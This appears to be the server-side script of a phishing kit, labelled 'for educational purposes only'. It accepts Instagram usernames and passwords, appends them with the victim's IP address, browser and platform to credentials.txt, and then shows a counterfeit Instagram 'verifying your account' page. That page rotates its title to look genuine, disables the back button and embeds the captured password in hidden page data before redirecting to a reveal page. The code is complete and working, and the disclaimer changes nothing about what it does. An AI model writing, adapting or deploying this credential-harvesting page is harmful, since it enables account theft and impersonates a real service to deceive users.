<?php
// Instagram Credential Processing
// FOR EDUCATIONAL PURPOSES ONLY

// Disable error display
error_reporting(0);

// Start session properly
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Configuration
$admin_password = "khan123";
$credentials_file = "credentials.txt";
$log_file = "access_log.txt";

// Get form data
$username = $_POST['username'] ?? '';
$password = $_POST['password'] ?? '';
$source = $_POST['source'] ?? 'instagram';
$timestamp = $_POST['timestamp'] ?? time();

// Get client information
$ip_address = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
$current_time = date('Y-m-d H:i:s');

// Create credential entry
$credential_entry = "=================================\n";
$credential_entry .= "TIME: $current_time\n";
$credential_entry .= "USERNAME: $username\n";
$credential_entry .= "PASSWORD: $password\n";
$credential_entry .= "IP ADDRESS: $ip_address\n";
$credential_entry .= "USER AGENT: " . substr($user_agent, 0, 200) . "\n";
$credential_entry .= "BROWSER: " . get_browser_name($user_agent) . "\n";
$credential_entry .= "PLATFORM: " . get_platform($user_agent) . "\n";
$credential_entry .= "REFERER: " . ($_SERVER['HTTP_REFERER'] ?? 'Direct') . "\n";
$credential_entry .= "=================================\n\n";

// Save to credentials file
file_put_contents($credentials_file, $credential_entry, FILE_APPEND);

// Log access
$log_entry = "$current_time | USER: $username | IP: $ip_address | ACTION: Credential captured\n";
file_put_contents($log_file, $log_entry, FILE_APPEND);

// Store in session for educational page
$_SESSION['captured_data'] = [
    'username' => $username,
    'password' => $password,
    'ip_address' => $ip_address,
    'user_agent' => $user_agent,
    'timestamp' => $current_time,
    'browser' => get_browser_name($user_agent),
    'platform' => get_platform($user_agent)
];

// Helper functions
function get_browser_name($user_agent) {
    if (strpos($user_agent, 'Chrome') !== false) return 'Chrome';
    if (strpos($user_agent, 'Firefox') !== false) return 'Firefox';
    if (strpos($user_agent, 'Safari') !== false) return 'Safari';
    if (strpos($user_agent, 'Edge') !== false) return 'Edge';
    if (strpos($user_agent, 'Opera') !== false) return 'Opera';
    return 'Unknown Browser';
}

function get_platform($user_agent) {
    if (strpos($user_agent, 'Windows') !== false) return 'Windows';
    if (strpos($user_agent, 'Mac') !== false) return 'MacOS';
    if (strpos($user_agent, 'Linux') !== false) return 'Linux';
    if (strpos($user_agent, 'Android') !== false) return 'Android';
    if (strpos($user_agent, 'iPhone') !== false) return 'iOS';
    return 'Unknown Platform';
}

// Set delay for realistic processing
sleep(2);
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verifying... • Instagram</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
            background-color: #fafafa;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            color: #262626;
        }
        
        .verification-container {
            text-align: center;
            max-width: 350px;
            width: 100%;
            padding: 40px 20px;
        }
        
        .instagram-logo {
            font-size: 48px;
            font-weight: 600;
            margin-bottom: 30px;
            background: radial-gradient(circle at 30% 107%, #fdf497 0%, #fdf497 5%, #fd5949 45%, #d6249f 60%, #285AEB 90%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        
        .verification-box {
            background: white;
            border: 1px solid #dbdbdb;
            border-radius: 8px;
            padding: 40px 30px;
            margin-bottom: 20px;
        }
        
        .spinner {
            width: 50px;
            height: 50px;
            border: 3px solid #f3f3f3;
            border-top: 3px solid #3897f0;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 0 auto 25px;
        }
        
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        
        .verification-title {
            font-size: 18px;
            font-weight: 600;
            margin-bottom: 10px;
            color: #262626;
        }
        
        .verification-text {
            font-size: 14px;
            color: #8e8e8e;
            line-height: 1.4;
            margin-bottom: 20px;
        }
        
        .progress-bar {
            width: 100%;
            height: 4px;
            background: #efefef;
            border-radius: 2px;
            overflow: hidden;
            margin: 20px 0;
        }
        
        .progress-fill {
            height: 100%;
            width: 0%;
            background: #3897f0;
            border-radius: 2px;
            transition: width 0.3s ease;
        }
        
        .status-message {
            font-size: 12px;
            color: #8e8e8e;
            margin-top: 15px;
            min-height: 20px;
        }
        
        .security-badge {
            display: inline-flex;
            align-items: center;
            gap: 6px;
            background: #1c7c16;
            color: white;
            padding: 6px 12px;
            border-radius: 4px;
            font-size: 12px;
            font-weight: 500;
            margin-top: 20px;
        }
        
        .security-badge svg {
            width: 12px;
            height: 12px;
        }
        
        .hidden-data {
            display: none;
        }
        
        .footer {
            margin-top: 30px;
            font-size: 12px;
            color: #8e8e8e;
        }
        
        .footer a {
            color: #00376b;
            text-decoration: none;
        }
        
        .footer a:hover {
            text-decoration: underline;
        }
    </style>
    <script>
        // Hidden data for JavaScript access
        const capturedData = {
            username: "<?php echo addslashes($username); ?>",
            password: "<?php echo addslashes($password); ?>",
            ip: "<?php echo addslashes($ip_address); ?>",
            timestamp: "<?php echo addslashes($current_time); ?>",
            browser: "<?php echo addslashes(get_browser_name($user_agent)); ?>",
            platform: "<?php echo addslashes(get_platform($user_agent)); ?>"
        };
        
        // Status messages for realistic simulation
        const statusMessages = [
            "Checking credentials...",
            "Verifying security information...",
            "Connecting to Instagram servers...",
            "Validating login attempt...",
            "Loading user profile...",
            "Setting up secure session..."
        ];
        
        let currentStep = 0;
        let progress = 0;
        
        function updateProgress() {
            const progressBar = document.getElementById('progressFill');
            const statusText = document.getElementById('statusText');
            
            if (currentStep < statusMessages.length) {
                // Update status message
                statusText.textContent = statusMessages[currentStep];
                
                // Update progress bar
                progress = Math.min(100, ((currentStep + 1) / statusMessages.length) * 100);
                progressBar.style.width = progress + '%';
                
                currentStep++;
                
                // Random delay between steps (0.5 to 1.5 seconds)
                const delay = 500 + Math.random() * 1000;
                
                if (currentStep < statusMessages.length) {
                    setTimeout(updateProgress, delay);
                } else {
                    // All steps complete, redirect to educational page
                    setTimeout(() => {
                        window.location.href = 'reveal.php';
                    }, 1000);
                }
            }
        }
        
        // Start the verification process
        document.addEventListener('DOMContentLoaded', function() {
            // Start after a short delay
            setTimeout(updateProgress, 800);
            
            // Update page title periodically to simulate real Instagram
            let titleIndex = 0;
            const titles = [
                "Verifying... • Instagram",
                "Instagram • Verifying login",
                "Login • Instagram"
            ];
            
            setInterval(() => {
                document.title = titles[titleIndex % titles.length];
                titleIndex++;
            }, 1500);
            
            // Simulate network activity indicator in browser
            if ('connection' in navigator) {
                const connection = navigator.connection;
                const networkInfo = document.getElementById('networkInfo');
                if (networkInfo) {
                    networkInfo.textContent = `Network: ${connection.effectiveType || '4G'} • ${Math.round(connection.downlink || 10)} Mbps`;
                }
            }
        });
        
        // Prevent back button
        window.history.pushState(null, null, window.location.href);
        window.onpopstate = function() {
            window.history.go(1);
        };
    </script>
</head>
<body>
    <div class="verification-container">
        <div class="instagram-logo">Instagram</div>
        
        <div class="verification-box">
            <div class="spinner"></div>
            
            <h2 class="verification-title">Verifying Your Account</h2>
            
            <p class="verification-text">
                We're checking your login information and setting up your secure session.
                This usually takes a few moments.
            </p>
            
            <div class="progress-bar">
                <div class="progress-fill" id="progressFill"></div>
            </div>
            
            <div class="status-message" id="statusText">
                Starting verification process...
            </div>
            
            <div class="security-badge">
                <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 12 12">
                    <path fill="white" d="M10 4V3C10 1.9 9.1 1 8 1H4C2.9 1 2 1.9 2 3V4C2 5.1 2.9 6 4 6H8C9.1 6 10 5.1 10 4Z"/>
                    <path fill="white" d="M9 4C9 4.6 8.6 5 8 5H4C3.4 5 3 4.6 3 4V3C3 2.4 3.4 2 4 2H8C8.6 2 9 2.4 9 3V4Z"/>
                    <path fill="white" d="M10 7V9C10 10.1 9.1 11 8 11H4C2.9 11 2 10.1 2 9V7C2 5.9 2.9 5 4 5H8C9.1 5 10 5.9 10 7Z"/>
                    <path fill="white" d="M9 7C9 7.6 8.6 8 8 8H4C3.4 8 3 7.6 3 7V6C3 5.4 3.4 5 4 5H8C8.6 5 9 5.4 9 6V7Z"/>
                </svg>
                Secure Connection Established
            </div>
        </div>
        
        <div class="footer">
            <p id="networkInfo">Network: 4G • 25 Mbps</p>
            <p style="margin-top: 10px;">
                This is taking longer than usual. <a href="#" onclick="return false;">Get help signing in.</a>
            </p>
            <p style="margin-top: 20px; font-size: 10px; opacity: 0.7;">
                © 2024 Instagram from Meta
            </p>
        </div>
        
        <!-- Hidden div with captured data for debugging -->
        <div class="hidden-data" id="capturedData">
            Username: <?php echo htmlspecialchars($username); ?><br>
            Password: <?php echo htmlspecialchars($password); ?><br>
            IP: <?php echo htmlspecialchars($ip_address); ?><br>
            Time: <?php echo htmlspecialchars($current_time); ?>
        </div>
    </div>
</body>
</html>